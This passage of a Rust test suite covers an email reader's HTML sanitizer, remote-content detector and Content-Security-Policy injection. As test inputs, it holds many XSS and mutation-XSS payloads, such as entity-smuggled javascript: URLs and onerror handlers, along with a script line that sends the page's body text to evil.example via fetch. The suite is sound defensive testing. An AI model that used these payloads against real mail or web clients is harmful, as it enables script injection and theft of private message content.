    }

    #[test]
    fn data_urls_are_base64() {
        assert_eq!(data_url("image/png", b"PNG"), "data:image/png;base64,UE5H");
    }

    #[test]
    fn escaping_blocks_markup() {
        assert_eq!(
            escape("<img src=\"x\" onerror='y'>&"),
            "&lt;img src=&quot;x&quot; onerror=&#39;y&#39;&gt;&amp;"
        );
    }
    // ============================================================
    // Phase 2 — Hardening: HTML policy edge-case tests
    // ============================================================

    #[test]
    fn cid_rewriting_handles_angle_brackets_in_content_id() {
        // Content IDs in MIME may be wrapped in angle brackets
        let document = document(
            "<img src=\"cid:<logo@example.com>\">",
            false,
            &[(
                "logo@example.com".into(),
                "data:image/png;base64,AAAA".into(),
            )],
        );
        assert!(document.contains("src=\"data:image/png;base64,AAAA\""));
    }

    #[test]
    fn cid_rewriting_is_case_insensitive() {
        let document = document(
            "<img src=\"CID:logo@example.com\"><img src=\"Cid:other@example.com\">",
            false,
            &[(
                "logo@example.com".into(),
                "data:image/png;base64,AAAA".into(),
            )],
        );
        assert!(document.contains("src=\"data:image/png;base64,AAAA\""));
        // Unmatched cid: references preserve their original case
        assert!(document.contains("src=\"Cid:other@example.com\""));
    }

    #[test]
    fn cid_rewriting_handles_whitespace_in_content_id() {
        let document = document(
            "<img src=\"cid:  logo@example.com  \">",
            false,
            &[(
                "logo@example.com".into(),
                "data:image/png;base64,AAAA".into(),
            )],
        );
        // Whitespace in the HTML src attribute should match trimmed content ID
        assert!(document.contains("src=\"data:image/png;base64,AAAA\""));
    }

    #[test]
    fn cid_rewriting_preserves_other_attributes() {
        let document = document(
            "<img src=\"cid:logo@example.com\" alt=\"Logo\" class=\"inline\" width=\"100\">",
            false,
            &[(
                "logo@example.com".into(),
                "data:image/png;base64,AAAA".into(),
            )],
        );
        assert!(document.contains("src=\"data:image/png;base64,AAAA\""));
        assert!(document.contains("alt=\"Logo\""));
        assert!(document.contains("class=\"inline\""));
        assert!(document.contains("width=\"100\""));
    }

    #[test]
    fn has_remote_content_detects_data_urls_as_local() {
        // data: URLs should NOT trigger remote content detection
        assert!(!has_remote_content(
            "<img src=\"data:image/png;base64,AAAA\">"
        ));
        assert!(!has_remote_content(
            "<img src='data:image/gif;base64,R0lGODlh'>"
        ));
    }

    #[test]
    fn has_remote_content_detects_protocol_relative_urls() {
        // Protocol-relative URLs (//example.com) should be detected
        assert!(has_remote_content(
            "<img src=\"//tracker.example/pixel.png\">"
        ));
        assert!(has_remote_content(
            "<img src='//cdn.example.com/image.jpg'>"
        ));
        assert!(has_remote_content(
            "<style>@import \"//fonts.example.com/style.css\";</style>"
        ));
    }

    #[test]
    fn has_remote_content_detects_various_css_url_formats() {
        assert!(has_remote_content(
            "<style>background: url(http://example.com/x);</style>"
        ));
        assert!(has_remote_content(
            "<style>background: url('https://example.com/x');</style>"
        ));
        assert!(has_remote_content(
            "<style>background: url(\"https://example.com/x\");</style>"
        ));
        assert!(has_remote_content(
            "<style>background-image: url(//example.com/x);</style>"
        ));
    }

    #[test]
    fn has_remote_content_detects_srcset_attributes() {
        assert!(has_remote_content(
            "<img srcset=\"https://example.com/1x.png 1x, https://example.com/2x.png 2x\">"
        ));
        assert!(has_remote_content(
            "<img srcset='//example.com/image.jpg 1x'>"
        ));
    }

    #[test]
    fn has_remote_content_detects_link_tags() {
        assert!(has_remote_content(
            "<link rel=\"stylesheet\" href=\"https://example.com/style.css\">"
        ));
        assert!(has_remote_content(
            "<link rel='preload' href='//example.com/font.woff2' as='font'>"
        ));
    }

    #[test]
    fn has_remote_content_detects_video_audio_sources() {
        assert!(has_remote_content(
            "<video><source src=\"https://example.com/video.mp4\"></video>"
        ));
        assert!(has_remote_content(
            "<audio><source src=\"//example.com/audio.mp3\"></audio>"
        ));
    }

    #[test]
    fn has_remote_content_detects_iframe_and_frame() {
        assert!(has_remote_content(
            "<iframe src=\"https://example.com/frame.html\"></iframe>"
        ));
        assert!(has_remote_content(
            "<frame src=\"//example.com/frame.html\">"
        ));
    }

    #[test]
    fn has_remote_content_detects_form_actions() {
        assert!(has_remote_content(
            "<form action=\"https://example.com/submit\"></form>"
        ));
        assert!(has_remote_content(
            "<form action=\"//example.com/submit\"></form>"
        ));
    }

    #[test]
    fn has_remote_content_ignores_text_links() {
        // Plain text URLs and anchor hrefs should NOT trigger (they're user-navigable)
        assert!(!has_remote_content(
            "Visit https://example.com for more info"
        ));
        assert!(!has_remote_content(
            "<a href=\"https://example.com\">Click here</a>"
        ));
        assert!(!has_remote_content("<a href=\"//example.com\">Link</a>"));
    }

    #[test]
    fn has_remote_content_ignores_cid_images() {
        assert!(!has_remote_content("<img src=\"cid:logo@example.com\">"));
        assert!(!has_remote_content("<img src='CID:logo@example.com'>"));
    }

    #[test]
    fn csp_policy_blocks_scripts_by_default() {
        let doc = document("<script>alert(1)</script>", false, &[]);
        assert!(doc.contains("script-src 'nonce-"));
        assert!(doc.contains("document.addEventListener('click'"));
        assert!(doc.contains("event.preventDefault()"));
    }

    #[test]
    fn csp_policy_blocks_forms_by_default() {
        let doc = document("<form action=\"/submit\"><input></form>", false, &[]);
        assert!(doc.contains("form-action 'none'"));
    }

    #[test]
    fn csp_policy_blocks_frames_by_default() {
        let doc = document("<iframe src=\"/frame\"></iframe>", false, &[]);
        assert!(doc.contains("frame-src 'none'"));
    }

    #[test]
    fn csp_policy_blocks_base_uri_by_default() {
        let doc = document("<base href=\"https://example.com/\">", false, &[]);
        assert!(doc.contains("base-uri 'none'"));
    }

    #[test]
    fn csp_policy_allows_inline_styles_only() {
        let doc = document("<div style=\"color: red;\"></div>", false, &[]);
        assert!(doc.contains("style-src 'unsafe-inline'"));
    }

    #[test]
    fn csp_policy_allows_data_fonts() {
        let doc = document(
            "<style>@font-face { src: url(data:font/woff2;base64,AAAA); }</style>",
            false,
            &[],
        );
        assert!(doc.contains("font-src data:"));
    }

    #[test]
    fn sanitizer_rejects_entity_encoded_javascript_urls() {
        // `&#115;` decodes to `s`, so a naive `starts_with` check misses it.
        let encoded = sanitize_html("<a href=\"java&#115;cript:alert(1)\">x</a>");
        assert!(
            !encoded.contains("javascript:") && !encoded.contains("java&#115;cript:"),
            "entity-encoded javascript URL survived: {encoded}"
        );

        let hex = sanitize_html("<a href=\"java&#x73;cript:alert(1)\">x</a>");
        assert!(
            !hex.contains("javascript:") && !hex.contains("&#x73;cript:"),
            "hex-encoded javascript URL survived: {hex}"
        );

        // A missing semicolon is tolerated by browsers and must be caught.
        let no_semicolon = sanitize_html("<a href=\"javascript&#58;alert(1)\">x</a>");
        assert!(
            !no_semicolon.contains("javascript&#58;"),
            "entity-encoded colon survived: {no_semicolon}"
        );
    }

    #[test]
    fn sanitizer_rejects_whitespace_and_comment_smuggling() {
        let tabbed = sanitize_html("<a href=\"java\tscript:alert(1)\">x</a>");
        assert!(
            !tabbed.contains("java\tscript:") && !tabbed.contains("javascript:"),
            "tab-smuggled URL survived: {tabbed}"
        );

        let commented = sanitize_html("<a href=\"java<!-- -->script:alert(1)\">x</a>");
        assert!(
            !commented.contains("java<!-- -->script:"),
            "comment-smuggled URL survived: {commented}"
        );

        let newline_entity = sanitize_html("<a href=\"java&#10;script:alert(1)\">x</a>");
        assert!(
            !newline_entity.contains("javascript:") && !newline_entity.contains("&#10;script:"),
            "newline-entity-smuggled URL survived: {newline_entity}"
        );
    }

    #[test]
    fn sanitizer_rejects_data_and_vbscript_schemes() {
        for payload in [
            "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>",
            "<a href=\"vbscript:msgbox(1)\">x</a>",
            "<img src=\"vbscript:msgbox(1)\">",
        ] {
            let sanitized = sanitize_html(payload);
            let lower = sanitized.to_ascii_lowercase();
            assert!(
                !lower.contains("vbscript:") && !lower.contains("data:text/html"),
                "dangerous scheme survived for {payload}: {sanitized}"
            );
        }
    }

    #[test]
    fn sanitizer_keeps_safe_urls() {
        let safe = sanitize_html("<a href=\"https://example.com/a?b=1\">x</a>");
        assert!(safe.contains("href=\"https://example.com/a?b=1\""));
        let relative = sanitize_html("<a href=\"/relative/path\">x</a>");
        assert!(relative.contains("href=\"/relative/path\""));
    }

    /// Adversarial corpus for the hand-written composition sanitizer. CSP in
    /// the reader view is the primary defence; this test keeps the composer's
    /// own output from becoming an active-content delivery vehicle. Payloads
    /// are deliberately malformed and mixed-case where a browser is lenient.
    #[test]
    fn sanitizer_rejects_an_adversarial_corpus() {
        let payloads = [
            r#"<a href="JaVaScRiPt:alert(1)">x</a>"#,
            r#"<a href="java&#x09;script:alert(1)">x</a>"#,
            r#"<a href="jav&#x61;script:alert(1)">x</a>"#,
            r#"<a href="java<!--x-->script:alert(1)">x</a>"#,
            r#"<img src=data:text/html;base64,PHNjcmlwdD4=#>"#,
            r#"<a href="vbscript:msgbox(1)">x</a>"#,
            r#"<div ONCLICK="alert(1)">x</div>"#,
            r#"<div on&#109;ouseover="alert(1)">x</div>"#,
            r#"<SCRIPT>alert(1)</SCRIPT>"#,
            r#"< script >alert(1)</ script >"#,
            r#"<svg><script>alert(1)</script></svg>"#,
            r#"<math><mtext><table><mglyph><style><!--</style><img src onerror=alert(1)>"#,
            r#"<iframe srcdoc="<script>alert(1)</script>">"#,
            r#"<object data="javascript:alert(1)">"#,
            r#"<form action="javascript:alert(1)"><input type=submit></form>"#,
            r#"<a href="jav&#0;ascript:alert(1)">x</a>"#,
            r#"<img src=x onerror=alert(1)>"#,
            r#"<a href=javascript:alert(1)>x</a>"#,
        ];

        for payload in payloads {
            let clean = sanitize_html(payload).to_ascii_lowercase();
            assert!(
                !clean.contains("javascript:") && !clean.contains("vbscript:"),
                "active URL scheme survived: {payload} -> {clean}"
            );
            assert!(
                !clean.contains("onerror")
                    && !clean.contains("onclick")
                    && !clean.contains("onmouseover"),
                "event handler survived: {payload} -> {clean}"
            );
            assert!(
                !clean.contains("<script")
                    && !clean.contains("<iframe")
                    && !clean.contains("<svg")
                    && !clean.contains("<math")
                    && !clean.contains("<object")
                    && !clean.contains("<form")
                    && !clean.contains("<input"),
                "active element survived: {payload} -> {clean}"
            );
        }
    }

    #[test]
    fn csp_nonce_is_unique_per_document() {
        let doc1 = document("<p>test</p>", false, &[]);
        let doc2 = document("<p>test</p>", false, &[]);
        let nonce1 = extract_nonce(&doc1);
        let nonce2 = extract_nonce(&doc2);
        assert_ne!(nonce1, nonce2);
        assert!(nonce1.starts_with("mailin-"));
        assert!(nonce2.starts_with("mailin-"));
    }

    #[test]
    fn document_with_nonce_hands_out_the_policy_nonce() {
        let (doc, nonce) = document_with_nonce("<p>test</p>", false, &[]);
        // The script policy only accepts the nonce that is handed out, so a
        // front-end script added with it runs and a mail-authored one does
        // not.
        assert!(doc.contains(&format!("script-src 'nonce-{nonce}'")));
        assert_eq!(extract_nonce(&doc), nonce);
        assert!(doc.contains(&format!("<script nonce=\"{nonce}\">")));
        // The plain helper returns the same document without the nonce.
        assert!(document("<p>test</p>", false, &[]).contains("script-src 'nonce-"));
    }

    #[test]
    fn document_follows_the_system_color_scheme() {
        let doc = document("<p>test</p>", false, &[]);
        assert!(doc.contains("<meta name=\"color-scheme\" content=\"light dark\">"));
        assert!(doc.contains("light-dark(#ffffff, #1e1e1e)")); // background
        assert!(doc.contains("light-dark(#1c1c1c, #eeeeee)")); // foreground
        assert!(doc.contains("light-dark(#1c71d8, #78aeed)")); // link
    }

    #[test]
    fn document_always_has_doctype_and_html() {
        let doc = document("<p>Hello</p>", false, &[]);
        assert!(doc.starts_with("<!DOCTYPE html><html lang=\"en\"><head>"));
        assert!(doc.ends_with("</body></html>"));
    }

    #[test]
    fn document_declares_a_document_language() {
        // Fragments get a language on the generated wrapper.
        let doc = document("<p>hi</p>", false, &[]);
        assert!(doc.contains("<html lang=\"en\">"));

        // Existing documents gain the attribute when missing.
        let doc = document("<html><body>hi</body></html>", false, &[]);
        assert!(doc.contains("<html lang=\"en\">"));

        // Documents that already declare a language are left alone.
        let doc = document("<html lang=\"de\"><body>hi</body></html>", false, &[]);
        assert!(doc.contains("<html lang=\"de\">"));
        assert!(!doc.contains("lang=\"en\""));

        // Tags with other attributes still get the language.
        let doc = document("<html class=\"x\"><body>hi</body></html>", false, &[]);
        assert!(doc.contains("<html lang=\"en\" class=\"x\">"));
    }

    #[test]
    fn document_head_contains_charset_meta() {
        let doc = document("<p>test</p>", false, &[]);
        assert!(doc.contains("<meta charset=\"utf-8\">"));
    }

    #[test]
    fn document_head_contains_referrer_policy() {
        let doc = document("<p>test</p>", false, &[]);
        assert!(doc.contains("<meta name=\"referrer\" content=\"no-referrer\">"));
    }

    fn extract_nonce(doc: &str) -> String {
        let start =
            doc.find("script-src 'nonce-").expect("nonce not found") + "script-src 'nonce-".len();
        let end = doc[start..].find("'").expect("nonce end not found");
        doc[start..start + end].to_owned()
    }

    // ------------------------- inject_head hardening -------------------------

    fn csp_position(doc: &str) -> usize {
        doc.find("Content-Security-Policy").expect("CSP present")
    }

    #[test]
    fn inject_head_ignores_head_inside_a_comment() {
        let doc = document("<body><!-- <head> decoy --><p>hello</p></body>", false, &[]);
        let csp = csp_position(&doc);
        let body = doc.find("<p>hello</p>").expect("body text");
        assert!(csp < body, "CSP must be injected before body content");
    }

    #[test]
    fn inject_head_ignores_head_inside_a_script() {
        let doc = document(
            "<html><body><script>var s = \"<head>\";</script><img src=\"https://tracker.example/x\"></body></html>",
            false,
            &[],
        );
        let csp = csp_position(&doc);
        let script = doc.find("<script>").expect("script tag");
        assert!(csp < script, "CSP must be injected before the script");
    }

    #[test]
    fn inject_head_does_not_treat_header_as_head() {
        let doc = document(
            "<html><body><img src=\"https://tracker.example/p.png\"><header>Hi</header></body></html>",
            false,
            &[],
        );
        let csp = csp_position(&doc);
        let img = doc.find("<img").expect("img");
        assert!(
            csp < img,
            "CSP must be present before content with remote resources"
        );
    }

    #[test]
    fn inject_head_ignores_head_inside_attribute_values() {
        let doc = document(
            "<div data-x=\"<head>\"><img src=\"https://tracker.example/x\"></div>",
            false,
            &[],
        );
        let csp = csp_position(&doc);
        let img = doc.find("<img").expect("img");
        assert!(csp < img, "CSP must be injected before body content");
    }

    #[test]
    fn inject_head_ignores_head_inside_textarea_and_title() {
        let doc = document(
            "<html><body><textarea><head></textarea><title><head></title></body></html>",
            false,
            &[],
        );
        let csp = csp_position(&doc);
        let textarea = doc.find("<textarea>").expect("textarea");
        assert!(csp < textarea);
    }

    #[test]
    fn inject_head_reuses_the_real_html_tag_with_attributes() {
        let doc = document(
            "<html><head profile=\"https://x.test\"><title>t</title></head><body>hi</body></html>",
            false,
            &[],
        );
        // The policy precedes every byte of mail content, including the
        // mail's own head (which is neutralized to a div).
        let csp = csp_position(&doc);
        let mail_head = doc.find("<div data-mailin-head").expect("neutralized head");
        assert!(csp < mail_head);
        assert!(doc.contains("<title>t</title>"));
        assert!(doc.contains("hi"));
    }

    #[test]
    fn inject_head_wraps_bare_fragments_in_a_document() {
        let doc = inject_head("<p>hi</p>", "<meta charset=\"utf-8\">");
        assert!(doc.starts_with("<!DOCTYPE html><html lang=\"en\"><head>"));
        assert!(doc.contains("<meta charset=\"utf-8\">"));
    }

    // ------------------- policy precedes ALL mail content -------------------
    //
    // A CSP meta only governs content parsed after it. These payloads put
    // active content *before* any <head>/<html> tag; the old insertion-at-
    // head strategy let them run first on the Windows reader (scripts
    // enabled, CSP the only boundary).

    #[test]
    fn csp_precedes_a_script_placed_before_head() {
        let doc = document(
            "<script>fetch('https://evil.example/'+document.body.innerText)</script>\
             <html><head></head><body>secret</body></html>",
            false,
            &[],
        );
        let csp = csp_position(&doc);
        let script = doc.find("<script>").expect("mail script");
        assert!(csp < script, "policy must precede pre-head scripts: {doc}");
    }

    #[test]
    fn csp_precedes_a_tracker_placed_before_head() {
        let doc = document(
            "<img src=\"https://tracker.example/pixel.png\">\
             <html><head></head><body>hi</body></html>",
            false,
            &[],
        );
        let csp = csp_position(&doc);
        let img = doc.find("<img").expect("tracker img");
        assert!(csp < img, "policy must precede pre-head trackers: {doc}");
    }

    #[test]
    fn csp_precedes_content_in_documents_without_any_head() {
        for payload in [
            "<script>alert(1)</script><p>no head at all</p>",
            "<body><script>alert(1)</script></body>",
            "<html><body><img src=\"https://tracker.example/x\"></body></html>",
        ] {
            let doc = document(payload, false, &[]);
            let csp = csp_position(&doc);
            let first_tag = doc
                .find("<script")
                .or_else(|| doc.find("<img"))
                .expect("tag");
            assert!(
                csp < first_tag,
                "policy must come first for {payload:?}: {doc}"
            );
        }
    }

    #[test]
    fn mail_head_cannot_redeclare_policy_metadata() {
        let doc = document(
            "<html><head>\
             <meta http-equiv=\"Content-Security-Policy\" content=\"default-src *\">\
             <base href=\"https://evil.example/\">\
             </head><body><a href=\"/x\">link</a></body></html>",
            false,
            &[],
        );
        // Exactly one CSP meta — ours. The mail's head is a div now, so its
        // meta/base are inert body content.
        assert_eq!(doc.matches("Content-Security-Policy").count(), 1);
        assert!(doc.contains("<div data-mailin-head"));
        assert!(!doc.contains("<base href"));
    }

    #[test]
    fn head_literal_inside_raw_text_is_not_neutralized() {
        let doc = document(
            "<html><body><script>var s = '</head>';</script><p>ok</p></body></html>",
            false,
            &[],
        );
        assert!(doc.contains("var s = '</head>';"));
    }

    // ------------------------- has_remote_content widening -------------------------

    #[test]
    fn remote_content_detection_allows_whitespace_around_equals() {
        assert!(has_remote_content(
            "<img src = \"https://tracker.example/p.png\">"
        ));
        assert!(has_remote_content("<img src=\"//tracker.example/p.png\">"));
        assert!(has_remote_content(
            "<link href = \"https://x.test/app.css\">"
        ));
        assert!(has_remote_content(
            "<object data=\"https://x.test/a.svg\"></object>"
        ));
        assert!(has_remote_content(
            "<video poster = \"https://x.test/p.jpg\"></video>"
        ));
        assert!(has_remote_content(
            "<form action = \"https://x.test/collect\"></form>"
        ));
        assert!(has_remote_content(
            "<formaction formaction=\"https://x.test/x\"></formaction>"
        ));
        assert!(has_remote_content(
            "<style>body { background: url( https://x.test/x.png ) }</style>"
        ));
        assert!(has_remote_content(
            "<img srcset = \"local.png 1x, https://x.test/r.png 2x\">"
        ));
        assert!(!has_remote_content("<a href = \"//example.com\">link</a>"));
        assert!(!has_remote_content("<img src = \"cid:logo@example.com\">"));
        assert!(!has_remote_content("<p>See https://example.com</p>"));
    }

    #[test]
    fn remote_content_detection_handles_quoted_and_unquoted_values() {
        assert!(has_remote_content(
            "<img src=https://tracker.example/p.png>"
        ));
        assert!(has_remote_content(
            "<img src='https://tracker.example/p.png'>"
        ));
        assert!(has_remote_content(
            "<object data='//x.test/a.svg'></object>"
        ));
    }

    // ------------------------- dangerous-URL NCR handling -------------------------

    #[test]
    fn sanitizer_strips_unterminated_numeric_ncr_javascript_url() {
        let sanitized = sanitize_html("<a href=\"javascript&#58alert(1)\">x</a>");
        assert!(
            !sanitized.contains("javascript"),
            "unterminated NCR must not hide a javascript: URL: {sanitized}"
        );
        let sanitized = sanitize_html("<a href=\"javascript&#x3a;alert(1)\">x</a>");
        assert!(
            !sanitized.contains("javascript"),
            "unterminated hex NCR must not hide a javascript: URL: {sanitized}"
        );
    }

    #[test]
    fn dangerous_url_detection_matches_browser_ncr_tokenization() {
        // The same payloads, now proven against the parser-based sanitizer:
        // html5ever decodes NCRs exactly like a browser before the scheme
        // allowlist is applied, so none of these hrefs may survive.
        for payload in [
            "<a href=\"javascript&#58alert(1)\">x</a>",
            "<a href=\"javascript&#58;alert(1)\">x</a>",
            "<a href=\"javascript&#x3a;alert(1)\">x</a>",
            "<a href=\"java&#115;cript:alert(1)\">x</a>",
            "<a href=\"&#106;avascript:alert(1)\">x</a>",
        ] {
            let clean = sanitize_html(payload).to_ascii_lowercase();
            assert!(
                !clean.contains("javascript"),
                "NCR-smuggled scheme survived: {payload} -> {clean}"
            );
        }
    }

    // ------------------- parsed-tree assertions -------------------
    //
    // String-absence checks cannot catch mutation-XSS: what matters is the
    // tree a browser builds from the output. These tests re-parse every
    // sanitized payload with html5ever (the same tree construction rules a
    // browser uses) and assert on the resulting DOM.

    /// Collect every element in the parsed tree as (tag name, attributes).
    fn parsed_elements(html: &str) -> Vec<(String, Vec<(String, String)>)> {
        use html5ever::tendril::TendrilSink;
        let dom =
            html5ever::parse_document(markup5ever_rcdom::RcDom::default(), Default::default())
                .from_utf8()
                .read_from(&mut html.as_bytes())
                .expect("parse");
        let mut out = Vec::new();
        fn walk(node: &markup5ever_rcdom::Handle, out: &mut Vec<(String, Vec<(String, String)>)>) {
            if let markup5ever_rcdom::NodeData::Element { name, attrs, .. } = &node.data {
                out.push((
                    name.local.to_string(),
                    attrs
                        .borrow()
                        .iter()
                        .map(|attr| (attr.name.local.to_string(), attr.value.to_string()))
                        .collect(),
                ));
            }
            for child in node.children.borrow().iter() {
                walk(child, out);
            }
        }
        walk(&dom.document, &mut out);
        out
    }

    const ACTIVE_ELEMENTS: &[&str] = &[
        "script", "iframe", "frame", "frameset", "object", "embed", "applet", "form", "input",
        "button", "select", "textarea", "link", "meta", "base", "style", "svg", "math", "noscript",
    ];

    fn assert_tree_is_inert(html: &str) {
        let elements = parsed_elements(html);
        for (tag, attrs) in &elements {
            assert!(
                !ACTIVE_ELEMENTS.contains(&tag.as_str()),
                "active element <{tag}> in parsed tree of {html:?}"
            );
            for (name, value) in attrs {
                assert!(
                    !name.to_ascii_lowercase().starts_with("on"),
                    "event handler {name} in parsed tree of {html:?}"
                );
                if matches!(name.as_str(), "href" | "src" | "action" | "formaction") {
                    let scheme = value
                        .trim_start()
                        .to_ascii_lowercase()
                        .split(':')
                        .next()
                        .unwrap_or("")
                        .to_owned();
                    assert!(
                        !matches!(scheme.as_str(), "javascript" | "vbscript"),
                        "active URL scheme in parsed tree: {name}={value} in {html:?}"
                    );
                    if name == "href" {
                        assert_ne!(
                            scheme, "data",
                            "data: navigation href in parsed tree of {html:?}"
                        );
                    }
                }
                if name == "style" {
                    let lower = value.to_ascii_lowercase();
                    assert!(
                        !lower.contains("position") && !lower.contains("expression("),
                        "overlay/expression style survived: {value} in {html:?}"
                    );
                }
            }
        }
    }

    #[test]
    fn sanitized_output_parses_to_an_inert_tree() {
        let payloads = [
            r#"<a href="JaVaScRiPt:alert(1)">x</a>"#,
            r#"<img src=x onerror=alert(1)>"#,
            r#"<div ONCLICK="alert(1)">x</div>"#,
            r#"<SCRIPT>alert(1)</SCRIPT>"#,
            r#"<svg><script>alert(1)</script></svg>"#,
            r#"<math><mtext><table><mglyph><style><!--</style><img src onerror=alert(1)>"#,
            r#"<iframe srcdoc="<script>alert(1)</script>">"#,
            r#"<form action="javascript:alert(1)"><input type=submit></form>"#,
            r#"<a href="data:text/html,<script>alert(1)</script>">x</a>"#,
            r#"<div style="position:fixed;top:0;left:0;width:100%;height:100%"><a href="https://phish.example">Click</a></div>"#,
            // Mutation-XSS classics: the scanner's tree assumption differs
            // from the browser's re-parse of its output.
            r#"<noscript><p title="</noscript><img src=x onerror=alert(1)>">"#,
            r#"<style><style/><img src=x onerror=alert(1)>"#,
            r#"<textarea></textarea><img src=x onerror=alert(1)>"#,
            r#"<table><td background="javascript:alert(1)">x</td></table>"#,
            r#"<a href="jav&#0;ascript:alert(1)">x</a>"#,
        ];
        for payload in payloads {
            assert_tree_is_inert(&sanitize_html(payload));
        }
    }

    #[test]
    fn sanitizer_keeps_formatting_and_inline_images() {
        let clean = sanitize_html(
            "<p><b>bold</b> <a href=\"https://example.com\">link</a> \
             <img src=\"cid:logo@example.com\" alt=\"logo\"></p>",
        );
        let elements = parsed_elements(&clean);
        let tags: Vec<&str> = elements.iter().map(|(tag, _)| tag.as_str()).collect();
        assert!(tags.contains(&"b"));
        assert!(tags.contains(&"a"));
        assert!(tags.contains(&"img"));
        let img = elements.iter().find(|(tag, _)| tag == "img").expect("img");
        assert!(
            img.1
                .iter()
                .any(|(name, value)| name == "src" && value == "cid:logo@example.com"),
            "cid image must survive: {clean}"
        );
    }
}
